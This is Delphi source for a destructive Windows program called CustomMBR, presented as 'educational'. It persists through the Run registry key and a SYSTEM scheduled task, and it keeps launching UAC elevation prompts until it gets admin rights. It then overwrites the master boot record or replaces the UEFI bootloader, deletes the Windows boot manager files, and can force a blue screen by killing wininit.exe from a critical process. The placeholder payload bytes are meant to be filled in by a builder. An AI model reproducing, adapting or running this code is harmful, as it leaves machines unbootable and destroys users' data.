program CustomMBR_Image;

uses
  SysUtils, Windows, Messages, Forms, TNTSystem, TNTRegistry, TNTSysUtils, ShellAPI, TlHelp32, WinXP;

type
  TDriveLayoutInformationMbr = record
    Signature: DWORD;
  end;

type
  TDriveLayoutInformationGpt = record
    DiskId: TGuid;
    StartingUsableOffset: Int64;
    UsableLength: Int64;
    MaxPartitionCount: DWORD;
  end;

type
  TPartitionInformationGpt = record
    PartitionType: TGuid;
    PartitionId: TGuid;
    Attributes: Int64;
    Name: array [0..35] of WideChar;
  end;

type
  TDriveLayoutInformationEx = record
    PartitionStyle: DWORD;
    PartitionCount: DWORD;
    DriveLayoutInformation: record
      case Integer of
        0: (Mbr: TDriveLayoutInformationMbr);
        1: (Gpt: TDriveLayoutInformationGpt);
    end;
    PartitionEntry: array [0..15] of TPartitionInformationGpt;
  end;

const
  PARTITION_STYLE_MBR = 0;
  PARTITION_STYLE_GPT = 1;
  IOCTL_DISK_GET_DRIVE_LAYOUT_EX = $00070050;

const
  MBRCode: array[0..65535] of AnsiChar = #$31#$32#$33#$34#$35;

  UEFICode: array [0..262143] of AnsiChar = #$35#$34#$33#$32#$31;

function CheckTokenMembership(TokenHandle: THandle; SIdToCheck: PSID; var IsMember: Boolean): Boolean; StdCall; external AdvApi32;
function RtlAdjustPrivilege(Privilege: Integer; bEnablePrivilege, IsThreadPrivilege: Boolean; var PreviousValue: Boolean): Integer; stdcall; external 'ntdll.dll';
function NtRaiseHardError(ErrorStatus, NumberOfParameters, UnicodeStringParameterMask: Integer; Parameters: Pointer; ValidResponseOption: Integer; var Response: Integer): Integer; stdcall; external 'ntdll.dll';
function RtlSetProcessIsCritical(unu: DWORD; Proc: Pointer; doi: DWORD): LongInt; stdcall; external 'ntdll.dll';
procedure SaveRegistryWideString(x: WideString; RootKey: HKEY; Key, ValueName: String);

var
  Registry: TTNTRegistry;
begin
  Registry := TTNTRegistry.Create;
  Registry.RootKey := RootKey;
  Registry.OpenKey(Key, True);
  Registry.WriteString(ValueName, x);
  Registry.Free;
end;

procedure DeleteRegistryValue(RootKey: HKEY; Key, ValueName: String);
var
  Registry: TTNTRegistry;
begin
  Registry := TTNTRegistry.Create;
  Registry.RootKey := RootKey;
  Registry.OpenKey(Key, True);
  Registry.DeleteValue(ValueName);
  Registry.CloseKey;
  Registry.Free;
end;

function IsAdmin: Boolean;
const
  SECURITY_NT_AUTHORITY: TSIDIdentifierAuthority = (Value: (0, 0, 0, 0, 0, 5));
  SECURITY_BUILTIN_DOMAIN_RID = $00000020;
  DOMAIN_ALIAS_RID_ADMINS = $00000220;
var
  psidAdministrators: PSID;
Begin
  Result := AllocateAndInitializeSid(SECURITY_NT_AUTHORITY, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0,0,0,0,0,0, psidAdministrators);
  if Result and (not CheckTokenMembership(0, psidAdministrators, Result)) then Result := False;
  FreeSid(psidAdministrators);
end;

function ExecuteProcessAsAdmin(FileName, Params: WideString; nShow: Integer): THandle;
var
  ShExecInfo: TShellExecuteInfoW;
begin
  Result := 0;
  FillChar(ShExecInfo, SizeOf(ShExecInfo), 0);
  ShExecInfo.cbSize := SizeOf(ShExecInfo);
  ShExecInfo.fMask := SEE_MASK_NOCLOSEPROCESS;
  ShExecInfo.lpFile := PWideChar(FileName);
  ShExecInfo.lpParameters := PWideChar(Params);
  ShExecInfo.lpVerb := 'runas';
  ShExecInfo.nShow := nShow;
  if ShellExecuteExW(@ShExecInfo) then Result := ShExecInfo.hProcess;
end;

function WideWinExec(CommandLine: WideString; nShow: Integer): TProcessInformation;
var
  StartUpInfo: TStartUpInfo;
  ProcInfo: TProcessInformation;
begin
  FillChar(startUpInfo, SizeOf(TStartUpInfo), 0);
  StartUpInfo.cb := SizeOf(TStartUpInfo);
  StartUpInfo.wShowWindow := nShow;
  StartUpInfo.dwFlags := STARTF_USESHOWWINDOW;
  Windows.CreateProcessW(nil, PWideChar(CommandLine), nil, nil, True, NORMAL_PRIORITY_CLASS, nil, nil, StartUpInfo, ProcInfo);
  Result := ProcInfo;
end;

function KillTask(FileName: WideString): Boolean;
const
  PROCESS_TERMINATE = $0001;
var
  ContinueLoop: Boolean;
  SnapshotHandle: THandle;
  ProcessEntry: TProcessEntry32W;
begin
  Result := False;
  SnapshotHandle := CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
  ProcessEntry.dwSize := SizeOf(ProcessEntry);
  ContinueLoop := Process32FirstW(SnapshotHandle, ProcessEntry);

  while ContinueLoop do begin
    if (WideUpperCase(WideExtractFileName(ProcessEntry.szExeFile)) = WideUpperCase(FileName)) or (WideUpperCase(ProcessEntry.szExeFile) = WideUpperCase(FileName))
    then Result := TerminateProcess(OpenProcess(PROCESS_TERMINATE, False, ProcessEntry.th32ProcessID), 0);
    ContinueLoop := Process32NextW(SnapshotHandle, ProcessEntry);
  end;

  CloseHandle(SnapshotHandle);
end;

function DiskSignature(Drive: Integer): DWORD;
var
  hDevice: THandle;
  DriveLayoutInfo: TDriveLayoutInformationEx;
  BytesReturned: DWORD;
begin
  hDevice := CreateFile(PChar('\\.\PhysicalDrive' + IntToStr(Drive)), 0, FILE_SHARE_READ or FILE_SHARE_WRITE, nil, OPEN_EXISTING, 0, 0);
  DeviceIoControl(hDevice, IOCTL_DISK_GET_DRIVE_LAYOUT_EX, nil, 0, @DriveLayoutInfo, SizeOf(DriveLayoutInfo), BytesReturned, nil);
  Result := DriveLayoutInfo.PartitionStyle;
  CloseHandle(hDevice);
end;

procedure BlueScreenOfDeath;
var
  hToken: THandle;
  TokenPriv: TOKEN_PRIVILEGES;
  PrevTokenPriv: TOKEN_PRIVILEGES;
  ReturnLength: Cardinal;
begin
  if OpenProcessToken(GetCurrentProcess, TOKEN_ADJUST_PRIVILEGES or TOKEN_QUERY, hToken) then begin
    try
      if LookupPrivilegeValue(nil, PChar('SeDebugPrivilege'), TokenPriv.Privileges[0].Luid) then begin
        TokenPriv.PrivilegeCount := 1;
        TokenPriv.Privileges[0].Attributes  := SE_PRIVILEGE_ENABLED;
        ReturnLength := 0;
        PrevTokenPriv := TokenPriv;
        AdjustTokenPrivileges(hToken, False, TokenPriv, SizeOf(PrevTokenPriv), PrevTokenPriv, ReturnLength);
      end;
    finally
      CloseHandle(hToken);
    end;
  end;

  RtlSetProcessIsCritical(1, nil, 0);
  KillTask('wininit.exe');
end;

function MyExitWindows(RebootParam: Longword): Boolean;
var
  TTokenHd: THandle;
  TTokenPvg, rTTokenPvg: TTokenPrivileges;
  cbtpPrevious: DWORD;
  pcbtpPreviousRequired: DWORD;
  tpResult: Boolean;
const
  SE_SHUTDOWN_NAME = 'SeShutdownPrivilege';
begin
  if Win32Platform = VER_PLATFORM_WIN32_NT then begin
    tpResult := OpenProcessToken(GetCurrentProcess, TOKEN_ADJUST_PRIVILEGES or TOKEN_QUERY, TTokenHd);
    if tpResult then begin
      tpResult := LookupPrivilegeValue(nil, SE_SHUTDOWN_NAME, TTokenPvg.Privileges[0].Luid);
      TTokenPvg.PrivilegeCount := 1;
      TTokenPvg.Privileges[0].Attributes := SE_PRIVILEGE_ENABLED;
      cbtpPrevious := SizeOf(rTTokenPvg);
      pcbtpPreviousRequired := 0;
      if tpResult then Windows.AdjustTokenPrivileges(TTokenHd, False, TTokenPvg, cbtpPrevious, rTTokenPvg, pcbtpPreviousRequired);
    end;
  end;

  Result := ExitWindowsEx(RebootParam, 0);
end;


var
  i, DiskType: Integer;
  hFile, nw: Cardinal;
  sDisk, Ending: String;
begin
  //Ask user for prompt
  if AnsiLowerCase(ParamStr(1)) <> '-bypasswarning' then begin
    if Application.MessageBox('This app is made only for educational purposes.' + #13#10 +
                              'If you run this app your computer will be destroyed' + #13#10 +
                              'and files may be unrecoverable. If you do not know' + #13#10 +
                              'what you are doing, better stop. Do you still wish to continue?',
                              'CustomMBR', MB_YESNO or MB_DEFBUTTON2) <> IDYES then Exit;
  end;

  //Add to autoruns registry so even after startup there will be UAC prompts
  SaveRegistryWideString(WideParamStr(0) + ' -BypassWarning', HKEY_CURRENT_USER, 'Software\Microsoft\Windows\CurrentVersion\Run', 'CustomMBR');

  //Spam UAC prompts
  if not IsAdmin then begin
    PostMessage(FindWindow('Shell_TrayWnd', nil), WM_COMMAND, 419, 0);
    while ExecuteProcessAsAdmin(WideParamStr(0), '-BypassWarning', SW_SHOW) = 0 do PostMessage(FindWindow('Shell_TrayWnd', nil), WM_COMMAND, 419, 0);
    Exit;
  end;

  //Delete autoruns after getting admin
  DeleteRegistryValue(HKEY_CURRENT_USER, 'Software\Microsoft\Windows\CurrentVersion\Run', 'CustomMBR');

  //Add app to scheduled tasks with admin rights
  WideWinExec(PWideChar('schtasks.exe /Create /TN CustomMBR /ru SYSTEM /SC ONSTART /TR "' + WideParamStr(0) + ' -BypassWarning"'), SW_HIDE);
  DiskType := DiskSignature(0);

  //If UEFI find drive with bootx64.efi and replace it
  if DiskType = PARTITION_STYLE_GPT then begin
    for i := 0 to 16 do begin
      sDisk := '\\?\HarddiskVolume' + IntToStr(i);
      if FileExists(sDisk +'\EFI\Boot\bootx64.efi') then begin
        hFile := CreateFileA(PChar(sDisk +'\EFI\Boot\bootx64.efi'), GENERIC_ALL, FILE_SHARE_WRITE or FILE_SHARE_READ, nil, CREATE_ALWAYS, 0, 0);
        WriteFile(hFile, UEFICode[0], Length(UEFICode), nw, nil);
        CloseHandle(hFile);

        SysUtils.DeleteFile(sDisk +'\EFI\Microsoft\Boot\bootmgfw.efi');
        SysUtils.DeleteFile(sDisk +'\EFI\Microsoft\Boot\bootmgr.efi');
        SysUtils.DeleteFile(sDisk +'\EFI\Microsoft\Boot\memtest.efi');
      end;
    end;
  end;

  //If MBR overwrite first sectors
  if DiskType = PARTITION_STYLE_MBR then begin
    hFile := CreateFileA('\\.\PhysicalDrive0', GENERIC_ALL, FILE_SHARE_WRITE or FILE_SHARE_READ, nil, OPEN_EXISTING, 0, 0);
    WriteFile(hFile, MBRCode[0], Length(MBRCode), nw, nil);
    CloseHandle(hFile);
  end;

  Ending := '0'; //This is needed to modify this value in Builder
  if Ending = '1' then if DiskType = PARTITION_STYLE_MBR then BlueScreenOfDeath else MyExitWindows(EWX_REBOOT or EWX_FORCE); //BSOD or Reboot
  if Ending = '2' then MyExitWindows(EWX_REBOOT or EWX_FORCE); //Reboot
  if Ending = '3' then Exit //Nothing
end.
